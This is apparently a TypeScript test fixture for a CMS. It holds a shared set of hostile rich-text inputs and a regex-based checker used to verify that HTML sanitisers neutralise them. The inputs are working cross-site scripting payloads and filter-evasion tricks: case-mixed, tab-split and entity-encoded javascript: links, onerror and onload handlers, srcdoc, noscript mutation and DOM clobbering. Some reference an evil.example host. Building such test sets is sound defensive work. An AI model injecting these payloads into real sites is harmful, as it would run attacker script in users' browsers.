/**
 * The shared hostile rich-text set (P4-PL-02, kyp/plans/phase-4-seo-cms.md): inputs an admin (or an attacker
 * with an admin session) could paste into any rich-text field. Every sanitiser that stores or shows rich text
 * runs the whole set — the API's sanitiser on save, the website's renderer and the admin viewer — and checks
 * the output with `findUnsafeRichText`: none of it may come out executable.
 *
 * `mustKeep` is text the sanitiser should leave readable, so a test also notices a sanitiser that simply
 * throws everything away.
 */

export interface HostileRichTextCase {
  name: string;
  html: string;
  /** Plain text that should survive, if any. */
  mustKeep?: string;
}

export const HOSTILE_RICH_TEXT: readonly HostileRichTextCase[] = [
  { name: 'script tag', html: '<p>Hello</p><script>alert(1)</script>', mustKeep: 'Hello' },
  { name: 'script tag in upper case', html: '<SCRIPT>alert(1)</SCRIPT><p>ok</p>', mustKeep: 'ok' },
  { name: 'script with a src', html: '<script src="https://evil.example/x.js"></script><p>ok</p>' },
  {
    name: 'image with onerror',
    html: '<img src="x" onerror="alert(1)"><p>after</p>',
    mustKeep: 'after',
  },
  {
    name: 'event handler on a paragraph',
    html: '<p onclick="alert(1)">Click</p>',
    mustKeep: 'Click',
  },
  { name: 'event handler on a link', html: '<a href="/games" onmouseover="alert(1)">Games</a>' },
  { name: 'javascript: link', html: '<a href="javascript:alert(1)">x</a>' },
  { name: 'javascript: link in mixed case', html: '<a href="JaVaScRiPt:alert(1)">x</a>' },
  { name: 'javascript: link split by a tab', html: '<a href="java\tscript:alert(1)">x</a>' },
  { name: 'javascript: link with entities', html: '<a href="&#106;avascript&#58;alert(1)">x</a>' },
  { name: 'vbscript: link', html: '<a href="vbscript:msgbox(1)">x</a>' },
  {
    name: 'data: link',
    html: '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  },
  { name: 'data: image', html: '<img src="data:image/svg+xml,<svg onload=alert(1)>">' },
  { name: 'iframe', html: '<iframe src="https://evil.example"></iframe><p>ok</p>' },
  { name: 'iframe with srcdoc', html: '<iframe srcdoc="<script>alert(1)</script>"></iframe>' },
  { name: 'object and embed', html: '<object data="x.swf"></object><embed src="x.swf">' },
  { name: 'SVG with a script', html: '<svg><script>alert(1)</script></svg><p>ok</p>' },
  { name: 'SVG with onload', html: '<svg onload="alert(1)"><circle r="1"/></svg>' },
  { name: 'MathML with a link', html: '<math><mi xlink:href="javascript:alert(1)">x</mi></math>' },
  {
    name: 'form and button',
    html: '<form action="https://evil.example"><button>Go</button></form>',
  },
  { name: 'input with autofocus', html: '<input autofocus onfocus="alert(1)">' },
  {
    name: 'style tag',
    html: '<style>body { background: url(javascript:alert(1)) }</style><p>ok</p>',
  },
  { name: 'style attribute', html: '<p style="background:url(javascript:alert(1))">Styled</p>' },
  { name: 'meta refresh', html: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">' },
  { name: 'base tag', html: '<base href="https://evil.example/"><a href="/x">x</a>' },
  { name: 'link tag', html: '<link rel="stylesheet" href="https://evil.example/x.css">' },
  { name: 'HTML comment', html: '<!-- <script>alert(1)</script> --><p>Hi</p>', mustKeep: 'Hi' },
  { name: 'broken tag', html: '<p>Hi<img src=x onerror=alert(1)//', mustKeep: 'Hi' },
  { name: 'nested quotes', html: '<a href="/x" title="&quot;><script>alert(1)</script>">x</a>' },
  { name: 'template tag', html: '<template><script>alert(1)</script></template><p>ok</p>' },
  { name: 'noscript trick', html: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">' },
  { name: 'id and name clobbering', html: '<p id="cookie" name="location">x</p>' },
  {
    name: 'target blank without rel',
    html: '<a href="https://evil.example" target="_blank">x</a>',
  },
  {
    name: 'oversized content',
    html: `<p>${'<b>deep</b>'.repeat(5000)}</p>${'<div>'.repeat(500)}x${'</div>'.repeat(500)}`,
  },
];

/** What executable or page-changing output looks like. Each match is one problem. */
const UNSAFE_PATTERNS: readonly { name: string; pattern: RegExp }[] = [
  { name: 'script element', pattern: /<script/i },
  { name: 'event handler attribute', pattern: /<[^>]+\son[a-z]+\s*=/i },
  {
    name: 'javascript: URL',
    pattern: /(href|src|action|formaction|xlink:href)\s*=\s*["']?\s*javascript:/i,
  },
  { name: 'vbscript: URL', pattern: /(href|src)\s*=\s*["']?\s*vbscript:/i },
  { name: 'data: URL', pattern: /(href|src)\s*=\s*["']?\s*data:/i },
  { name: 'frame or object', pattern: /<(iframe|frame|object|embed|applet)\b/i },
  { name: 'form control', pattern: /<(form|input|button|textarea|select)\b/i },
  { name: 'style element or attribute', pattern: /<style|\sstyle\s*=/i },
  { name: 'meta, base or link element', pattern: /<(meta|base|link)\b/i },
  { name: 'svg or math', pattern: /<(svg|math)\b/i },
  { name: 'srcdoc', pattern: /\ssrcdoc\s*=/i },
  { name: 'id or name attribute', pattern: /<[^>]+\s(id|name)\s*=/i },
  { name: 'new window without noopener', pattern: /target\s*=\s*["']?_blank(?![^>]*noopener)/i },
];

const NAMED_ENTITIES: Readonly<Record<string, string>> = {
  colon: ':',
  tab: '\t',
  newline: '\n',
  lpar: '(',
  rpar: ')',
};

/**
 * The output as a browser reads a URL in it: numeric and a few named entities decoded, and the tabs and
 * line breaks a browser ignores inside a scheme removed, so `java&#9;script:` is seen as `javascript:`.
 */
function asBrowserReadsIt(html: string): string {
  return html
    .replace(/&#x([0-9a-f]+);?/gi, (_match, hex: string) => String.fromCodePoint(parseInt(hex, 16)))
    .replace(/&#(\d+);?/g, (_match, decimal: string) => String.fromCodePoint(Number(decimal)))
    .replace(/&([a-z]+);/gi, (match, name: string) => NAMED_ENTITIES[name.toLowerCase()] ?? match)
    .replace(/[\t\n\r\0]/g, '');
}

/** The problems in a sanitiser's output: empty when nothing in it could run or change the page. */
export function findUnsafeRichText(html: string): string[] {
  const decoded = asBrowserReadsIt(html);
  return UNSAFE_PATTERNS.filter(({ pattern }) => pattern.test(html) || pattern.test(decoded)).map(
    ({ name }) => name,
  );
}
